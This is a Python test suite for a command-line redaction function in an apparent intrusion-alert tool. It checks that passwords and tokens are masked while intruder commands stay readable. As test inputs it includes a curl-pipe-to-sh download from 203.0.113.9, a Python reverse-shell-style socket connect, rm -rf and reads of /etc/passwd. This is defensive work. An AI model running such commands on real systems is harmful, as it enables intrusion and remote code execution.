    ("$name", "$ecret123"), ("$Name", "$" + M), ("$1", "$1x"[:2]), ("${name}", "${" + m + "}"), ("$ inside", "Zq7$xKp2w"),
    ("/x", "/" + M), ("/etc/x", "/etc/" + m), ("/home/x", "/home/bob/" + m), ("/tmp/X", "/tmp/" + M),
    ("/x/y", "/zq7x/kp2w"), ("//x", "//" + M), ("./x", "./" + M), ("../x", "../" + M),
    ("~x", "~" + M), ("~/x", "~/" + m), ("~x/y", "~zq7x/kp2w"),
    ("-x", "-" + M), ("--X", "--" + M), ("--x", "--" + m), ("-alpha5", "-zqxkp"), ("--x=y", "--zq7x=kp2w"),
    ("-x=y", "-zq7x=kp2w"), ("-", "-zq"),
    ("@x", "@" + M), ("#x", "#" + M), ("=x", "=" + M), ("%x", "%" + M), ("+x", "+" + M), (".x", "." + M),
    ("_x", "_" + M), (":x", ":" + M), (",x", "," + M), ("!x", "!" + M), ("^x", "^" + M), ("*x", "*" + M),
    ("?x", "?" + M), ("[x]", "[" + M + "]"), ("{x}", "{" + M + "}"),
    ("x=y", "Zq7x=Kp2w"), ("x=y lower", "zq7x=kp2w"), ("X=Y upper", "ZQ7X=KP2W"), ("NAME=value", "PASS=" + M),
    ("x=", m + "="), ("X==", "ZQ7XKP2W=="),
    ("x:y", "Zq7x:Kp2w"), ("x@y", "Zq7x@Kp2w"), ("x/y", "Zq7x/Kp2w"), ("x.y", "Zq7x.Kp2w"), ("x,y", "Zq7x,Kp2w"),
    ("x;y", "Zq7x;Kp2w"), ("x&y", "Zq7x&Kp2w"), ("x|y", "Zq7x|Kp2w"), ("x%y", "Zq7x%Kp2w"), ("x+y", "Zq7x+Kp2w"),
    ("x-y", "Zq7x-Kp2w"), ("x_y", "Zq7x_Kp2w"), ("x#y", "Zq7x#Kp2w"), ("x?y", "Zq7x?Kp2w"), ("x!y", "Zq7x!Kp2w"),
    ("x*y", "Zq7x*Kp2w"), ("x~y", "Zq7x~Kp2w"), ("x^y", "Zq7x^Kp2w"), ("x\\y", "Zq7x\\Kp2w"), ("x'y", "Zq7x'Kp2w"),
    ("x\"y", "Zq7x\"Kp2w"), ("x`y", "Zq7x`Kp2w"), ("x(y)", "Zq7x(Kp2w)"), ("x<y>", "Zq7x<Kp2w>"),
    ("x y", "Zq7x Kp2w"), ("x y z", "my " + M + " pass"), (" x", " " + M), ("x ", M + " "),
    ("x\\ty", "Zq7x\tKp2w"), ("x\\ny", "Zq7x\nKp2w"), ("x\\n", M + "\n"),
    ("digits#", "48273#" + M), ("digits/", "48273/" + M), ("digits?", "48273?" + M),
    ("host", m + ".io"), ("host2", "zq7x-kp2w.com"), ("host internal", m + ".internal"), ("Host upper", M + ".com"),
    ("host:port", m + ".example.com:8443"), ("email-like", "P@ssw0rd.com"), ("user@host", "zq7x@kp2w.com"),
    ("user@ip", "zq7xkp@10.0.0.9"), ("ip", "10.20.30.40"), ("ip:port", "10.20.30.40:8080"), ("ip-like", "999.888.777.666"),
    ("host:/path", "zq7x.io:/" + M), ("ip in word", "Zq10.20.30.40Kp"),
    ("file.sql", m + ".sql"), ("file.key", "zq7x_rsa.key"), ("file.c", "Zq7xKp.c"), ("file.txt", M + ".txt"),
    ("file.conf", "zq7x.conf"), ("dir/file", "zq7x/kp2w.sql"),
    ("b64 pad", "WnE3eEtwMnc="), ("b64 nopad", "WnE3eEtwMnd2YjlU"), ("b64 pad2", "WnE3eEtwMnd2Yjk9PQ=="),
    ("b64 / +", "Wn/3eEt+Mnd2Yjk="), ("b64 long /", "QWxhZGRpbjpvcGVuIHNlc2FtZQ/x+Yz=="), ("b32 pad", "MZXW6YTBOI======"),
    ("hex8", "5a713778"), ("hex16", "5a7137784b703277"), ("hex32", "5a7137784b7032775a7137784b703277"),
    ("hex40", "5a7137784b7032775a7137784b7032775a713778"),
    ("uuid", "5a713778-4b70-3277-9a71-37784b703277"),
    ("url", "https://" + m + ".io/x"), ("url host", "http://" + M), ("url unknown scheme", "abc://" + M),
    ("url creds", "https://bob:" + M + "@example.com/"),
    ("token gh", GH), ("token glpat", GLPAT), ("token glpat2", GLPAT2), ("token tg", TG), ("token jwt", JWT),
    ("token aws", AWS), ("token aws noslash", AWSNOSLASH), ("token akia", AKIA), ("token npm", NPM),
    ("token slack", SLACK), ("token stripe", STRIPE), ("token pm2", PM2KEY), ("token discord", DISCORD),
    ("unicode e-acute", M + "\u00e9"), ("unicode nbsp", "Zq7x\u00a0Kp2w"), ("unicode fullwidth", "\uff3aq7xKp2w"),
    ("unicode zwsp", "Zq7x\u200bKp2w"), ("unicode cyrillic", "Zq7x\u0440\u0430ss"), ("ctrl esc", "Zq7x\x1bKp2w"),
    ("ctrl cr", "Zq7xKp2w\r"),
    ("long 80", (M * 10)), ("crypt hash", "$6$zq7xsalt$" + "hAsHhAsH" * 5),
]

KEEP = ["https://", "http://", "abc://", "example.com", ".internal", ".com", ".io", ".sql", ".key", ".txt", ".conf",
        "/etc/", "/home/bob/", "/tmp/", "PASS=", "bob:", "my ", " pass", "$6$", ".local", ".de", ".sh"]


def twin(secret):
    """The same shape with other letters and digits. What makes the shape (endings, folders) stays. A piece
    of a secret that a line shows, and the line of its twin does not show, was shown because of the secret."""
    keep = [False] * len(secret)
    for token in KEEP:
        at = secret.find(token)
        while at >= 0:
            keep[at:at + len(token)] = [True] * len(token)
            at = secret.find(token, at + 1)
    if secret.endswith(".c"):
        keep[-2:] = [True, True]
    hexish = re.fullmatch(r"[0-9a-f-]{8,}|[0-9A-F-]{8,}", secret)
    out = []
    for c, kept in zip(secret, keep):
        if kept or not c.isascii():
            out.append(c)
        elif c.isdigit():
            out.append(str((int(c) + 1) % 10))
        elif hexish and c in "abcdefABCDEF":
            out.append(chr(ord(c) + 1) if c not in "fF" else chr(ord(c) - 5))
        elif c.isalpha():
            base = 97 if c.islower() else 65
            out.append(chr((ord(c) - base + 13) % 26 + base))
        else:
            out.append(c)
    return "".join(out)


def shown_piece(line, base, secret):
    """The longest piece of the secret (3 characters or more, with a letter or digit in it) that the line
    shows, and that the line of the same command with another secret (base) does not show."""
    n = len(secret)
    if not any(secret[i:i + 3] in line for i in range(n - 2)):
        return ""
    for size in range(n, 2, -1):
        for start in range(n - size + 1):
            piece = secret[start:start + size]
            if piece in line and piece not in base and any(c.isalnum() for c in piece):
                return piece
    return ""


def limit(secret, piece, line):
    """THE ACCEPTED LIMITS, as the program's docstring says them: why this shown piece of a secret is no
    failure of the rule. None: it is one."""
    if secret.startswith("~/") or (secret.startswith("/") and mod.rooted(secret)):
        if mod.plain_path(secret) is not None:
            return "it looks exactly like a plain file path in a real folder"
    if mod.IP.match(secret) or mod.USERHOST_IP.match(secret):
        return "it looks exactly like an IP address"
    if mod.HOST.match(secret):
        return "it looks like a host name with a known ending"
    if secret.startswith("-"):
        return "it looks like a switch"
    match = mod.URL.match(secret)
    if match and match.group(1) in mod.SCHEMES:
        return "it looks like an internet address whose parts look like words"
    for word in line.replace('"', " ").replace("'", " ").split():       # a part of an address in the line
        if "://" in word and piece in word.split("://", 1)[1] and all(mod.url_part(p) == p for p in re.split("[/?#]", piece)):
            return "it looks like a part of an internet address that looks like a word"
    if mod.IP.match(piece) and ("[%s" % piece in line or ",%s" % piece in line):
        return "the piece is an IP address that stands alone in a hidden word"
    return None


def corpus():
    """(id, argv maker) for every command of the corpus."""
    out = []
    for line in ARGV_TEXT.replace("{AK}", AKIA).strip("\n").split("\n"):
        if line and not line.startswith("#"):
            words = shlex.split(line[2:] if line[:2] in ("L ", "P ") else line)
            out.append(("A%03d" % len(out), lambda s, w=words: [a.replace("{S}", s) for a in w]))
    blocks, cur, end = [], [], None
    for line in SHELL_TEXT.strip("\n").split("\n"):          # a command can go on: a here-document, a backslash
        cur.append(line)
        if end is not None:
            if line.strip() != end:
                continue
            end = None
        elif line.endswith("\\"):
            continue
        else:
            match = re.search(r"<<-?\s*'?([A-Za-z_]+)'?", line)
            if match and "<<<" not in line:
                end = match.group(1)
                continue
        blocks.append("\n".join(cur))
        cur = []

    def fill(text, s):
        inner = "".join("\\" + c if c in '\\"$`' else c for c in s)
        return ["sh", "-c", text.replace("{Q}", q(s)).replace("{DQI}", inner).replace("{SQI}", s.replace("'", "'\\''"))
                .replace("{S}", s)]

    for n, text in enumerate(blocks):
        out.append(("H%03d" % n, lambda s, t=text: fill(t, s)))
    return out


def passwords():
    rnd = random.Random(SEED)
    alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#%^*-_=+.,:/?~$'\" "
    pool = []
    for _ in range(3000):                    # everything a password can hold
        pool.append("".join(rnd.choice(alphabet) for _ in range(rnd.randint(6, 24))))
    for _ in range(2000):                    # letters and digits only
        pool.append("".join(rnd.choice(alphabet[:62]) for _ in range(rnd.randint(4, 16))))
    for _ in range(500):                     # digits only
        pool.append("".join(rnd.choice("0123456789") for _ in range(rnd.randint(4, 10))))
    for _ in range(500):                     # small letters only
        pool.append("".join(rnd.choice(alphabet[:26]) for _ in range(rnd.randint(4, 12))))
    for _ in range(1000):                    # a character that means something to a shell or to the rule in first place
        pool.append(rnd.choice("$'\" #?@:=/-") + "".join(rnd.choice(alphabet[:62]) for _ in range(rnd.randint(4, 12))))
    return [p.strip() for p in pool if len(p.strip()) >= 4] + COMMON


def info(text):
    print("INFO  show      " + text, flush=True)


class TestShow(unittest.TestCase):
    def test_01_commands_that_hold_a_secret(self):
        """122 commands that hold a password or a key: hidden in every one, and the rest is readable"""
        wrong = []
        for argv, hide, keep in SECRETS:
            line = show(argv)
            bad = [s for s in hide if s in line] + ["(missing) " + s for s in keep if s not in line]
            if bad:
                wrong.append("%r -> %s %s" % (argv, line, bad))
        info("%d of %d: the secret is hidden and the rest is readable" % (len(SECRETS) - len(wrong), len(SECRETS)))
        self.assertEqual(wrong, [])
        self.assertEqual(len(SECRETS), 122)

    def test_02_commands_of_an_intruder(self):
        """38 commands of an intruder stay readable, 26 of them exactly as typed; 35 the review found too well hidden"""
        wrong, exact = [], 0
        for argv, want in INTRUDER:
            line = show(argv, limit=400)
            if line == want if isinstance(want, str) else all(s in line for s in want):
                exact += isinstance(want, str)
            else:
                wrong.append("%r -> %s (want %s)" % (argv, line, want))
        info("%d of %d readable (%d of them shown exactly as typed)" % (len(INTRUDER) - len(wrong), len(INTRUDER), exact))
        for argv, want in OVERHIDE:
            if show(argv, limit=400) != want:
                wrong.append("%r -> %s (want %s)" % (argv, show(argv, limit=400), want))
        self.assertEqual(wrong, [])
        self.assertIn('"[code hidden: 28 characters; addresses in it: 203.0.113.9]"',
                      show(["sh", "-c", "sh -c 'sh -c \"sh -c \\\"curl http://203.0.113.9/x|sh\\\"\"'"]))
        self.assertEqual((len(INTRUDER), exact, len(OVERHIDE)), (38, 26, 35))

    def test_03_the_honest_limits(self):
        """the limits list is true: each of these shapes is still shown"""
        gone = []
        for argv, secret, why in LIMITS + REVIEW_SHOWN:
            line = show(argv)
            if secret in line:
                info("shown: %-44s %s" % (line[:60], why))
            else:
                gone.append("no longer shown, take it off the list: %r -> %s" % (argv, line))
        self.assertEqual(gone, [])
        self.assertEqual(len(LIMITS), 6)

    def test_04_fuzz_in_the_places_where_a_secret_goes(self):
        """made-up passwords ($ quotes blanks # ? @ : = / - too) in 24 places where a secret goes: none shown, not even 3 characters"""
        pool = passwords()
        tried = whole = part = 0
        examples = []
        bases = [show(slot("\x00"), limit=400) for slot in SLOTS]     # the same command without the secret
        for secret in pool:
            for n, slot in enumerate(SLOTS):
                if secret in bases[n]:
                    continue                 # the word is part of the command itself ("mysql", "test")
                tried += 1
                line = show(slot(secret), limit=400)
                piece = shown_piece(line, bases[n], secret)
                if piece:
                    whole += piece == secret
                    part += piece != secret
                    if len(examples) < 15:
                        examples.append("place %d %r -> %s   [%s]" % (n, slot(secret), line, piece))
        info("%d passwords in %d places, %d tries: the whole password shown in %d, a piece of it in %d"
             % (len(pool), len(SLOTS), tried, whole, part))
        self.assertEqual(examples, [])
        self.assertEqual((len(pool), len(SLOTS), tried, whole, part), FUZZ_NUMBERS)

    def test_05_fuzz_as_a_loose_word(self):
        """the same passwords as a loose word next to a program the rule does not know: shown only inside the limits"""
        pool = passwords()
        tried = 0
        kinds = {}
        bases = [show(slot("\x00"), limit=400) for slot in LOOSE]
        for secret in pool:
            for n, slot in enumerate(LOOSE):
                if secret in bases[n]:
                    continue
                tried += 1
                line = show(slot(secret), limit=400)
                piece = shown_piece(line, bases[n], secret)
                if piece:
                    kinds.setdefault(limit(secret, piece, line) or "OTHER", []).append(
                        "%r -> %s   [%s]" % (slot(secret), line, piece))
        got = sum(len(rows) for rows in kinds.values())
        info("%d tries: something of the password shown in %d" % (tried, got))
        for kind, rows in sorted(kinds.items()):
            info("  %s: %d, for example %s" % (kind, len(rows), rows[0]))
        self.assertEqual(kinds.get("OTHER", []), [])      # a shape that is not on the limits list
        self.assertEqual((tried, got), LOOSE_NUMBERS)

    def test_06_the_examples_of_the_plan(self):
        """the examples the owner's plan and the README show"""
        for argv, want in (
                (["mysql", "-u", "shop", "-pMyDbPassword"], "mysql -u *** -p***"),
                (["curl", "-u", "admin:hunter2", "https://example.com/api"], "curl -u *** https://example.com/api"),
                (["psql", "postgresql://shop:Tr0ub4dor@localhost:5432/shop"], "psql postgresql://***@localhost:5432/shop"),
                (["./backup.sh", "hunter2", "/var/backups"], "./backup.sh *** /var/backups"),
                (["sh", "-c", "echo hunter2 | sudo -S apt-get update"], 'sh -c "echo *** | sudo -S apt-get update"'),
                (["sh", "-c", "id; curl -s http://203.0.113.9/x.sh | sh"], 'sh -c "id; curl -s http://203.0.113.9/x.sh | sh"'),
                (["grep", "-r", "password", "/var/www"], "grep -r *** /var/www"),
                (["apt-get", "install", "-y", "nmap"], "apt-get install -y nmap"),
                (["python3", "-c", "import socket;s=socket.socket();s.connect((\"203.0.113.9\",4444))"],
                 'python3 -c "[code hidden: 63 characters; addresses in it: 203.0.113.9]"')):
            self.assertEqual(show(argv), want)

    def test_07_a_long_command_shows_its_beginning_and_its_end(self):
        """a long command shows its beginning and its end, 200 characters at most; odd characters cannot break a line"""
        argv = ["ls"] + ["/var/www/site%02d/public" % i for i in range(40)] + ["--password=hunter2secret"]
        line = show(argv)
        self.assertLessEqual(len(line), 200)
        self.assertGreater(len(line), 170)
        self.assertTrue(line.startswith("ls /var/www/site00/public /var/www/site01/public"))
        self.assertTrue(line.endswith(" /var/www/site39/public --password=***"), line)
        self.assertEqual(line.count(" ... "), 1)
        ascii_line = mod.show_ascii(argv)
        self.assertEqual(ascii_line, line)
        # an intruder who pads the front does not push the rest out of sight
        line = show(["sh", "-c", "true; " * 34 + "curl http://203.0.113.9/x | sh"])
        self.assertLessEqual(len(line), 200)
        self.assertTrue(line.endswith('curl http://203.0.113.9/x | sh"'), line)
        self.assertEqual(len(mod.show_ascii(["./t"] + ["/var/www/a"] * 40, 170)) <= 174, True)
        # the secret is hidden first: a cut can never leave a piece of it standing
        argv = ["./tool"] + ["/var/www/a"] * 17 + ["x" * 5 + "hunter2-secret-password"] + ["/var/www/a"] * 9
        self.assertNotIn("hunter2", show(argv))
        # a new line, a tab, an escape character or a NUL in an argument
        for arg in ("a\nb", "a\tb", "a\x1bb", "a\x00b", "a\rb"):
            got = mod.show_ascii(["./tool", "-v", arg])
            self.assertTrue(all(32 <= ord(c) < 127 for c in got), repr(got))
            self.assertNotIn("\n", got)
        self.assertEqual(show([]), "")
        self.assertEqual(show(["/usr/bin/id"]), "/usr/bin/id")

    def test_08_a_nasty_word_cannot_stall_the_rule(self):
        """a word of many parts with dots and no known ending (it took the lab's rule hours) is turned down at once"""
        # The watcher works every command line through in its one loop: a word that takes the rule
        # hours would stop it before its message is written. Each try runs in a process of its
        # own, so that a rule that stalls fails this test instead of hanging it.
        ptr = "1.0.0.0." * 8 + "ip6.arpa"              # the name of an IPv6 address for a reverse lookup: 34 parts
        for word in ("a." * 40, "a." * 2000, ptr, "ab-cd." * 600, ("a" * 60 + ".") * 60, "1." * 2000, "x" * 4000,
                     "a.b" * 1300, "www." * 900 + "example.corp"):
            started = time.monotonic()
            r = subprocess.run([sys.executable, "-I", PROGRAM, "show", "./tool", word, "cat", word], capture_output=True,
                               text=True, timeout=30)
            self.assertEqual(r.returncode, 0, word[:40])
            self.assertTrue(r.stdout.startswith("./tool ***"), r.stdout[:80])
            self.assertNotIn(word[:12], r.stdout)
            self.assertLess(len(r.stdout), 60)
            self.assertLess(time.monotonic() - started, 10, word[:40])
        # and real internet names are still told from words that only look like one
        for word, want in (("example.com", "example.com"), ("db-1.internal", "db-1.internal"), ("a.b.c.example.org:8443", "a.b.c.example.org:8443"),
                           ("example.c0m", "***"), ("Example.com", "***"), ("-x.example.com", "-***"), ("example.com.", "***"),
                           ("a..example.com", "***"), ("x" * 63 + ".example.com", "x" * 63 + ".example.com"),
                           ("x" * 64 + ".example.com", "***")):
            self.assertEqual(show(["./tool", word]), "./tool " + want, word)

    def test_09_the_commands_of_the_review(self):
        """every command with which the review broke the first rule: nothing of its secret is shown, not even 3 characters"""
        wrong = []
        for argv, secrets in REVIEW:
            line = show(argv, limit=1000)
            other = list(argv)
            for secret in sorted(secrets, key=len, reverse=True):
                other = [a.replace(secret, twin(secret)) for a in other]
            base = show(other, limit=1000)
            for secret in secrets:
                piece = shown_piece(line, base, secret)
                if piece:
                    wrong.append("%r -> %s   [%s]" % (argv, line, piece))
        info("%d commands of the review: something of the secret shown in %d" % (len(REVIEW), len(wrong)))
        self.assertEqual(wrong, [])
        self.assertEqual(len(REVIEW), 142)

    def test_10_a_command_cannot_forge_the_marks(self):
        """a command cannot write the rule's own marks: a word that holds one is hidden as a whole"""
        for argv, want in ((["rm", "-rf", "/***"], "rm -rf ***"), (["cat", "/tmp/***", "***.sh"], "cat ***"),
                           (["ls", "a/[text", "hidden]/b"], "ls a/[text ***"), (["cat", "/etc/passwd", "..."], "cat /etc/passwd ***"),
                           (["cat", "x", chr(0x2026)], "cat x ***"), (["ls", "x/[code", "hidden:", "9"], "ls x/[code *** 9"),
                           (["sh", "-c", "ls '-p***' /x/***; echo ..."], 'sh -c "ls \'***\'; echo ***"'),
                           (["cat", "/tmp/a", "x", "***", "y"], "cat /tmp/a x *** y")):
            self.assertEqual(show(argv), want)
        # two hidden words are one mark, but a mark is never joined into a neighbour word
        self.assertEqual(show(["./tool", "a1", "b2", "/etc/x", "c3"]), "./tool *** /etc/x ***")
        self.assertEqual(show(["cat", "/var/www/" + "a1B2c3D4" * 3, "zz"]), "cat /var/www/*** zz")
        # the list of addresses says when it leaves some out
        line = show(["python3", "-c", "a='1.1.1.1 8.8.8.8 9.9.9.9 4.4.4.4';c('203.0.113.9')"])
        self.assertEqual(line, 'python3 -c "[code hidden: 52 characters; addresses in it: 1.1.1.1, 8.8.8.8, 9.9.9.9, 4.4.4.4 and 1 more]"')
        # a here-document's body cannot swallow what comes after it
        self.assertEqual(show(["sh", "-c", ": <<X\n'\nX\ncurl http://203.0.113.9/x | sh"]),
                         'sh -c ": <<X [text hidden]; curl http://203.0.113.9/x | sh"')

    def test_11_the_corpus(self):
        """769 commands people really type x 164 shapes of a secret: nothing of a secret is shown outside the limits"""
        commands = corpus()
        tried, inside, outside = 0, {}, []
        slowest = 0.0
        for tid, make in commands:
            for label, secret in SHAPES:
                if len(secret) < 3:
                    continue
                tried += 1
                started = time.perf_counter()
                line = show(make(secret), limit=100000)
                slowest = max(slowest, time.perf_counter() - started)
                if not any(secret[i:i + 3] in line for i in range(len(secret) - 2)):
                    continue
                piece = shown_piece(line, show(make(twin(secret)), limit=100000), secret)
                if not piece:
                    continue
                why = limit(secret, piece, line)
                if why:
                    inside[why] = inside.get(why, 0) + 1
                elif len(outside) < 40:
                    outside.append("%s [%s] %r -> %s   [%s]" % (tid, label, make(secret), line[:300], piece))
        info("%d commands x %d shapes, %d tries: shown inside the limits %d, outside %d (slowest call %.1f ms)"
             % (len(commands), len(SHAPES), tried, sum(inside.values()), len(outside), slowest * 1000))
        for why, count in sorted(inside.items()):
            info("  %5d  %s" % (count, why))
        self.assertEqual(outside, [])
        self.assertEqual((len(commands), len(SHAPES), tried), (769, 164, 125347))
        self.assertEqual(sum(inside.values()), CORPUS_INSIDE)

    def test_12_no_input_is_slow(self):
        """no input of 4096 bytes takes the rule long: 250 ms at most for a call (it needs about 5)"""
        n = 4000
        cases = [["sh", "-c", "1" * n], ["1" * n + " 1"], ["sh", "-c", "sh -c " + "1" * n],
                 ["sh", "-c", "sh -c sh\\ -c\\ sh\\\\\\ -c\\\\\\ " + "1" * n], ["\"'sh -c 'sh -c " + "1" * n], ["- x" * 1000],
                 ["```\"'sh -c " + "/" * n], ["env", "'$(<<A\n<<A\n" + "*" * n], ["sh", "-c", "`'sh -c 'sh -c x" + ".io" * 1300]]
        atoms = ["1", "a", "a.", "c.", "/", "$(", "${", "`", "'", '"', "\\", "(", ")", "<", ">", "<<a\n", ";", "|", "&", " ",
                 "\n", "=", "@", ":", "-", "*", "#", "a b", "1.1.1.1 ", "http://", "://", "$a", "0-", "x=", "***", "sh -c ", "a@",
                 "2>&1", "1>", "$'", "=(", "<(", "-p", "a/", ".com", "%"]
        places = [lambda s: ["./tool", s], lambda s: ["cat", s], lambda s: ["echo", s], lambda s: ["cat", "--x=" + s],
                  lambda s: ["env", "X=" + s, "id"], lambda s: ["curl", "http://" + s], lambda s: ["sh", "-c", s],
                  lambda s: ["sh", "-c", "cat " + s], lambda s: ["python3", "-c", s], lambda s: [s + " x"],
                  lambda s: ["sh", "-c", "cat <<EOF\n" + s + "\nEOF"], lambda s: ["cat"] + [s[i:i + 64] for i in range(0, 4032, 64)],
                  lambda s: ["sh", "-c", "sh -c sh\\ -c\\ sh\\\\\\ -c\\\\\\ " + s], lambda s: ["ssh", "h", s], lambda s: ["docker", "run", s, s[:40]]]
        for atom in atoms:
            for end in ("", "!"):
                text = (atom * n)[:n - len(end)] + end
                cases += [place(text) for place in places]
            cases += [place((atom * n)[:n // 2] + ("1" * n)[:n // 2]) for place in places[6:9]]
        slowest, worst = 0.0, None
        for argv in cases:
            started = time.perf_counter()
            line = mod.show_ascii(argv)
            took = time.perf_counter() - started
            if took > slowest:
                slowest, worst = took, argv
            self.assertLessEqual(len(line), 204)
        info("%d inputs of about 4000 characters: the slowest call took %.1f ms (%r ...)"
             % (len(cases), slowest * 1000, [a[:24] for a in worst[:3]]))
        self.assertLess(slowest, 0.25)

    def test_13_the_tables_and_the_way_out(self):
        """the rule's tables have the types its code expects, and a rule that fails gives the program's path alone"""
        kinds = {frozenset: "SHELLS SCRIPT HIDE_ALL HIDE_ALL_SUB PATTERN FIRST_LOOSE HAND_ON COMMON PLAIN GROUPS SHELL_WORD "
                            "CMD_NEXT RESERVED PUNCT KNOWN_DASH SINGLE_SECRET ATTACHED_P SCHEMES HIST DATA CODE_LONG DD_WORDS",
                 dict: "CODE SHELL_C PREFIX LEAD RUNS_IN NEXT_SECRET TAKES EARLY GLUED NO_VALUE LETTERS SUBS", set: "ROOTS",
                 str: "HIDE GAP IPV4 HOSTNAME", int: "LIMIT HEAD TAIL TEXT_MOST DEPTH_MOST", list: "TLDS EXT",
                 re.Pattern: "VERSIONED IMAGE SECRET CLUSTER LONG LONG_STRICT DASHNAME KTHREAD SUBWORD LOWWORD IDENT NUMBER "
                             "MODE FINDMODE ATTR OWNER VAR IP IP_IN HOST USERHOST USERHOST_IP LOGIN SCP ASSIGN ASSIGN_NAME "
                             "NAME EXPLICIT PATHSEG B64 FILEEXT URL URLWORD URLNUM URLMIX URLHOST QUOTED_HOST PLAINSEG "
                             "HOSTPORT QNAME RUN UUID HEXRUN CTRL QUOTE_IT WS FORGED BINEXT"}
        for kind, names in kinds.items():
            for name in names.split():
                self.assertIs(type(getattr(mod, name)), kind, name)
        for name in "CODE SHELL_C PREFIX NEXT_SECRET TAKES EARLY GLUED NO_VALUE".split():
            for key, value in getattr(mod, name).items():
                self.assertIs(type(value), tuple if name == "CODE" else frozenset, "%s[%s]" % (name, key))
        self.assertTrue(all(type(v) is str for pair in mod.CODE.values() for v in pair) and all(len(p) == 2 for p in mod.CODE.values()))
        self.assertTrue(all(type(v) is str for v in mod.LETTERS.values()))
        self.assertEqual((mod.LIMIT, mod.HEAD + mod.TAIL + len(mod.GAP) <= mod.LIMIT), (200, True))
        # Judge.line(): the one place that calls the rule. Whatever the rule raises, the line is the path.
        judge = types.SimpleNamespace(conf={"show_commands": True})
        rec = {"argv": ["sh", "-c", "id; mysql -pS3cretLab99"], "pid": 1, "memory": False, "named": False}
        self.assertEqual(mod.Judge.line(judge, rec, "/usr/bin/dash"), 'sh -c "id; mysql -p***"')
        got = mod.Judge.line(judge, dict(rec, argv=["/srv/a"] * 60), "/srv/app/.cache/x")
        self.assertTrue(got.endswith("/srv/a (file: /srv/app/.cache/x)") and " ... " in got and len(got) <= 200, got)
        for name, broken in (("CODE", None), ("show_ascii", None), ("TAKES", None), ("render", 7)):
            kept = getattr(mod, name)
            setattr(mod, name, broken)
            try:
                self.assertEqual(mod.Judge.line(judge, dict(rec, argv=["python3", "-c", "x", "-p", "S3cretLab99"]), "/usr/bin/python3.12"),
                                 "/usr/bin/python3.12", name)
            finally:
                setattr(mod, name, kept)

    def test_14_a_switch_that_does_not_always_take_the_next_word(self):
        """78 switches that do not ALWAYS take the next word are out of the tables: the word behind them is read as what it is"""
        wrong = []
        for table, tool, switch, argv in REMOVED:
            if tool == "runuser":
                self.assertNotIn(tool, mod.PREFIX)
            elif switch in getattr(mod, table).get(tool, ()):
                wrong.append("%s[%s] still holds %s" % (table, tool, switch))
            if argv and "hunter2" in show(argv):
                wrong.append("%r -> %s" % (argv, show(argv)))
        self.assertEqual(wrong, [])
        self.assertEqual(len(REMOVED), 78)
        # and the ones that stay take their value in every place: glued, apart, in a cluster
        for argv, want in ((["xargs", "-I{}", "-n1", "id"], "xargs -I{} -n1 id"), (["perl", "-MIO", "-I/var/tmp/lib", "x.pl"], "perl -MIO -I/var/tmp/lib x.pl"),
                           (["grep", "-A", "3", "-m1", "hunter2", "/var/www/.env"], "grep -A 3 -m1 *** /var/www/.env"),
                           (["docker", "compose", "-f", "/srv/c.yml", "exec", "-T", "db", "id"], "docker compose -f /srv/c.yml exec -T db id"),
                           (["docker", "compose", "down", "-v"], "docker compose down -v"),
                           (["timeout", "-k", "5", "30", "id"], "timeout -k 5 30 id"), (["taskset", "-c", "0", "id"], "taskset -c 0 id")):
            self.assertEqual(show(argv), want)


class TestCommand(unittest.TestCase):
    def setUp(self):
        self.lab = tempfile.mkdtemp(prefix="show-lab.")
        self.addCleanup(shutil.rmtree, self.lab, True)

    def run_show(self, *argv):
        return subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab, "show"] + list(argv),
                              capture_output=True, text=True, timeout=30)

    def test_the_show_command(self):
        """`auto-sec-breakin show ARG...` prints the line a message would show"""
        r = self.run_show("mysql", "-u", "shop", "-pMyDbPassword")
        self.assertEqual((r.returncode, r.stdout, r.stderr), (0, "mysql -u *** -p***\n", ""))
        r = self.run_show("sh", "-c", "id; curl -s http://203.0.113.9/x.sh | sh")
        self.assertEqual(r.stdout, 'sh -c "id; curl -s http://203.0.113.9/x.sh | sh"\n')
        r = self.run_show("--password", "hunter2")           # words that look like options of the program itself
        self.assertEqual(r.returncode, 0)
        self.assertNotIn("hunter2", r.stdout)
        r = self.run_show()
        self.assertEqual((r.returncode, r.stdout), (0, "\n"))

    def test_the_servers_own_top_folders(self):
        """a folder found in the server's / counts as a real folder; another one does not"""
        self.assertEqual(self.run_show("./backup.sh", "/data/dumps").stdout, "./backup.sh ***\n")
        os.mkdir(os.path.join(self.lab, "data"))
        with open(os.path.join(self.lab, "swapfile"), "w") as fh:      # a file in / is not a folder
            fh.write("x")
        os.mkdir(os.path.join(self.lab, "odd name;x"))
        self.assertEqual(self.run_show("./backup.sh", "/data/dumps").stdout, "./backup.sh /data/dumps\n")
        self.assertEqual(self.run_show("./backup.sh", "/swapfile/x").stdout, "./backup.sh ***\n")
        self.assertEqual(self.run_show("./backup.sh", "/nothere/x").stdout, "./backup.sh ***\n")
        # in the program's own memory the standard folders are untouched by this test
        self.assertNotIn("data", mod.ROOTS)


class Lines(unittest.TextTestResult):
    """One PASS or FAIL line per test, like the other suites."""

    @staticmethod
    def _name(test):
        cls, meth = test.id().split(".")[-2:]
        return "%-9s %s" % (cls[4:].lower(), test.shortDescription() or meth[5:].replace("_", " "))

    def addSuccess(self, test):
        super().addSuccess(test)
        print("PASS  " + self._name(test), flush=True)

    def addFailure(self, test, err):
        super().addFailure(test, err)
        print("FAIL  " + self._name(test), flush=True)

    def addError(self, test, err):
        super().addError(test, err)
        print("FAIL  %s (error)" % self._name(test), flush=True)

    def addSkip(self, test, reason):
        super().addSkip(test, reason)
        print("INFO  %s: not run here: %s" % (self._name(test), reason), flush=True)


FUZZ_NUMBERS = (7136, 24, 171241, 0, 0)
LOOSE_NUMBERS = (28544, 0)
CORPUS_INSIDE = 2525

if __name__ == "__main__":
    unittest.main(testRunner=unittest.TextTestRunner(resultclass=Lines, verbosity=0, stream=sys.stderr))
